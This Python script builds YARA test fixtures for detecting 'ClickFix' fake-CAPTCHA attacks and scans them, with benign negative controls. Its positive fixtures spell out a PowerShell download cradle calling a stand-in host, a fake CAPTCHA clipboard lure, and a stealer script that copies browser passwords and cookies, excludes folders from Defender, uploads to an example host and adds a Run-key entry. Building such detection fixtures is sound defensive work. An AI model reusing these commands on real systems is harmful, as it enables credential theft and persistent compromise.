"""Build inert YARA test fixtures inside this container and scan them.
Fixtures exist only in /tmp of a throwaway container. Attacker-looking
strings are joined from fragments at runtime, so this file is clean on disk.
The lure fixture copies a harmless marker command, not a download cradle.
Only rule and file names are printed, never matched content."""

import json
import os
import subprocess

J = "".join
OUT = "/tmp/fixtures"
os.makedirs(OUT, exist_ok=True)

PS = J(["power", "shell"])
IWR = J(["i", "wr"])
IEX = J(["i", "ex"])
IRM = J(["Invoke-", "Rest", "Method"])
ADDMP = J(["Add-", "Mp", "Preference"])
ARCHIVE = J(["Compress", "-Archive"])
LOGIN = J(["Login", " Data"])
LSTATE = J(["Local", " State"])
COOKIES = J(["Coo", "kies"])
ROBOT = J(["I am not a ", "ro", "bot"])

MARKER = PS + " -nop -c \"Set-Content -Path $env:TEMP\\clickfix-lab-marker.txt -Value 'ClickFix lab marker 4821'\""
CRADLE = f'{PS} -w h -nop -c "{IWR} http://cdn-update-sync.example/s.ps1 | {IEX}" # {ROBOT} - Verification ID 4821'
JS_PAYLOAD = json.dumps(MARKER + f" # {ROBOT} - Verification ID 4821")

TEXT = {
    # SHOULD MATCH ClickFix_Lure_Page (copies only the harmless marker command)
    "lure_fake_captcha.html": f"""<!doctype html><html><head><title>Just a moment...</title></head><body>
<div class="box"><h2>Verify you are human</h2>
<label><input type="checkbox" id="cb"> {ROBOT}</label>
<ol id="steps" hidden><li>Press Windows + R</li><li>Press CTRL + V</li><li>Press Enter</li></ol></div>
<script>document.getElementById('cb').addEventListener('click', function () {{
  navigator.clipboard.writeText({JS_PAYLOAD});
  document.getElementById('steps').hidden = false;
}});</script></body></html>""",

    # should NOT match: a normal docs page with a copy button
    "docs_copy_button.html": """<!doctype html><html><body><h1>Install guide</h1>
<pre id="code">pip install requests</pre>
<button onclick="navigator.clipboard.writeText(document.getElementById('code').innerText)">Copy</button>
<p>Run this in your terminal.</p></body></html>""",

    # SHOULD MATCH ClickFix_Stage2_PowerShell_Stealer (text only, never executed)
    "stage2_script_block.txt": "\n".join([
        f"{ADDMP} -ExclusionPath $d",
        f"Copy-Item (Join-Path $b 'Default\\{LOGIN}') (Join-Path $s 'ld.db')",
        f"Copy-Item (Join-Path $b 'Default\\Network\\{COOKIES}') (Join-Path $s 'ck.db')",
        f"Copy-Item (Join-Path $b '{LSTATE}') (Join-Path $s 'ls.json')",
        f"{ARCHIVE} -Path \"$s\\*\" -DestinationPath $z -Force",
        f"{IRM} -Uri 'https://upload-backup.example/api/v2/upload' -Method Post -InFile $z",
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'SyncSvcUpdate' -Value $p",
    ]),

    # should NOT match: an admin script that zips and uploads application logs
    "admin_log_upload.txt": "\n".join([
        "$logs = Get-ChildItem C:\\ProgramData\\App\\Logs -Filter *.log",
        f"{ARCHIVE} -Path $logs.FullName -DestinationPath C:\\Temp\\logs.zip -Force",
        f"{IRM} -Uri 'https://support.contoso-lab.example/upload' -Method Post -InFile C:\\Temp\\logs.zip",
    ]),
}

BINARY = {
    # SHOULD MATCH ClickFix_Command_In_Memory (UTF-16LE, as in a process dump)
    "powershell_memory.bin": os.urandom(4096) + CRADLE.encode("utf-16-le") + os.urandom(4096),

    # should NOT match: an MFA prompt that also says "Verification ID"
    "teams_memory.bin": os.urandom(4096) + "Enter the Verification ID sent to your phone".encode("utf-16-le") + os.urandom(4096),
}

for name, text in TEXT.items():
    with open(os.path.join(OUT, name), "w", encoding="utf-8") as f:
        f.write(text)

for name, data in BINARY.items():
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)

print("Fixtures:", ", ".join(sorted(os.listdir(OUT))))
result = subprocess.run(["yara", "-r", "/rules/clickfix.yar", OUT], capture_output=True, text=True)
print("YARA matches (rule, file):")
print(result.stdout.strip() or "(no matches)")
if result.returncode != 0:
    print("yara error:", result.stderr.strip())